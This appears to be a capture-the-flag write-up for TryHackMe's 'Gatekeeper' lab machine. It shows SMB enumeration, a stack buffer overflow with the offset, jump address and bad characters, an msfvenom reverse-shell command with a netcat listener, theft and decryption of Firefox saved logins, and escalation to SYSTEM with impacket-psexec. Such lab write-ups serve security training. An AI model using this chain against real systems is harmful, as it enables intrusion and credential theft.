# GATEKEEPER - TRYHACKME

0x00 — entry

“every system has a crack.
you just have to press where it hurts.”

target acquired. no creds. no context. just an IP staring back.
---

## 0x01 — recon

first instinct? scan it. don’t overthink.

`nmap -sC -sV <target>`

what stood out instantly:

SMB (expected)
RDP (meh)
31337 (yeah… that’s not normal)

arbitrary ports are never “random”
they’re invitations
<img width="438" height="235" alt="initial_scan" src="https://github.com/user-attachments/assets/17da339f-d9ae-4631-bac8-fe75d8e2b829" />

---

## 0x02 — SMB first, always

before touching the weird port, i checked SMB.

`smbclient -L //<target> -N`

found something interesting:

Users share → accessible
<img width="582" height="147" alt="smb_footprint" src="https://github.com/user-attachments/assets/64dcc351-447a-4620-9585-e3c284953584" />

---

drilled into it:

`smbclient //<target>/Users -N`

inside Share:
  gatekeeper.exe
<img width="765" height="205" alt="gatekeeperexe" src="https://github.com/user-attachments/assets/e29805cb-160b-486e-a659-3baed51d1ef9" />

---
random executable
shared over SMB
yeah… this screams “exploit me”

downloaded it.

--- 
## 0x03 — the weird port (31337)

quick fingerprint:
`nmap -p31337 -sV <target>`

response:
  Hello
  Hello  
  Hello
…okay.

that’s not HTTP. not anything standard.

custom binary service
input-driven
probably vulnerable
<img width="676" height="487" alt="binaryport" src="https://github.com/user-attachments/assets/382c3e4c-8e4c-405a-aed5-82c8c597c94a" />

---
## 0x04 — reversing the binary

time to poke it.

sent increasing payloads:

100 → ok  
200 → ok  
300 → ok  
~320 → crash

boom.

we have a crash window.

used cyclic pattern → found exact offset:
146 bytes → EIP control

---
## 0x06 — control the execution
classic structure:
[A * 146] + [EIP] + [NOP] + [shellcode]
found a JMP ESP:
0x080414c3
→ \xc3\x14\x04\x08

badchars:
\x00 \x0a \x0d

---
## 0x07 — weaponizing it
generated shell:
msfvenom -p windows/shell_reverse_tcp \
LHOST=<your-ip> \
LPORT=4444 \
-b "\x00\x0a\x0d" \
-f python

listener ready:
nc -lvnp 4444
fire exploit.

---
## 0x08 — foothold
connection hits.

we’re in:
<img width="650" height="348" alt="foothold" src="https://github.com/user-attachments/assets/53e54a68-057e-4752-9bde-b218ed7e9718" />
not admin. but not useless either.

---
## 0x09 — don’t rush, observe

desktop:

gatekeeper.exe
user.txt
Firefox.lnk

browser = creds
always.

---
## 0x0A — firefox rabbit hole

navigated to:

C:\Users\natbat\AppData\Roaming\Mozilla\Firefox\Profiles

found profiles:

ljfn812a.default-release
another one (ignored)

default-release = active profile
no guessing needed
<img width="919" height="370" alt="directory" src="https://github.com/user-attachments/assets/6a958f9a-6216-499c-8514-ad0bf518c93f" />

---
inside:

logins.json
key4.db
cert9.db

this is the jackpot
encrypted creds + keys
<img width="1311" height="804" alt="creds" src="https://github.com/user-attachments/assets/cf6ae078-51e4-412d-9f67-26d7a3c61c1d" />

---
## 0x0B — exfiltration
copied files → pulled via SMB → moved locally

ran:

python3 firefox_decrypt.py <profile_dir>

got creds:

user: mayor
pass: ********

<img width="939" height="195" alt="userpass" src="https://github.com/user-attachments/assets/6d634679-5f6b-43f1-a49c-ed5a1fc44cb0" />

---
## 0x0C — escalation

now we stop playing.

used creds with Impacket:
impacket-psexec gatekeeper/mayor:<pass>@<target>

<img width="712" height="359" alt="rooted" src="https://github.com/user-attachments/assets/58e3a35a-5d97-4368-a004-e8ddeff0b27f" />

result:

nt authority\system

---
## 0x0D — game over

from random binary
to SYSTEM

clean chain.

# attack chain

`SMB → binary → BOF → shell → Firefox creds → mayor → SYSTEM`

mistakes (real ones):
  1. almost ignored 31337
  2. rushed fuzzing initially
  3. almost skipped firefox

# final thought
the box wasn’t hard
it just required you to pay *attention*
